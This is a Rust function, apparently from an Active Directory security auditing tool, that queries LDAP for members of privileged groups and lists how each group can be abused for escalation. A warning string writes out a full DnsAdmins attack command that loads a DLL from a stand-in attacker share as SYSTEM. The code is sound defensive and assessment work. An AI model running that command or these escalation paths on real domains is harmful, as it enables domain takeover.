use super::*;

pub(in super::super) async fn check_privileged_group_abuse(
    ldap: &mut LdapClient,
    out: &Output,
) -> Vec<DangerousRight> {
    let dangerous_groups = [
        (
            "Account Operators",
            "Can reset passwords of non-DA users, add users to groups",
        ),
        (
            "Backup Operators",
            "Can backup/restore files, login locally to DC - path to AD database",
        ),
        (
            "Print Operators",
            "Can load kernel drivers, login locally to DC - SYSTEM",
        ),
        (
            "Server Operators",
            "Can start/stop services on DC, login locally - SYSTEM",
        ),
        (
            "Remote Desktop Users",
            "RDP access to DC - high value target",
        ),
        (
            "DnsAdmins",
            "Can load arbitrary DLL as SYSTEM via DNS service restart",
        ),
    ];

    let mut findings = Vec::new();

    for (group_name, note) in &dangerous_groups {
        let filter = format!("(&(objectClass=group)(cn={}))", group_name);
        let entries = match ldap.search(&filter, vec!["member", "cn"]).await {
            Ok(e) => e,
            Err(e) => {
                out.warn(&format!(
                    "[check-groups] LDAP search for '{}' failed: {}",
                    group_name, e
                ));
                continue;
            }
        };

        for entry in &entries {
            let members = attr_all(entry, "member");
            if !members.is_empty() {
                out.warn(&format!(
                    "{}: {} non-default member(s)",
                    group_name,
                    members.len()
                ));
                for m in &members {
                    // Extract CN from DN
                    let cn = m
                        .split(',')
                        .next()
                        .and_then(|part| part.strip_prefix("CN="))
                        .unwrap_or(m);
                    out.finding("  member:", cn);
                    findings.push(DangerousRight {
                        subject: cn.to_string(),
                        target: group_name.to_string(),
                        right: "GroupMembership".to_string(),
                        note: note.to_string(),
                    });
                }
            }
        }
    }

    // DnsAdmins special note - high impact
    if findings.iter().any(|f| f.target == "DnsAdmins") {
        out.critical("DnsAdmins member found - can inject malicious DLL via DNS server: dnscmd /config /serverlevelplugindll \\\\attacker\\share\\evil.dll");
    }

    findings
}
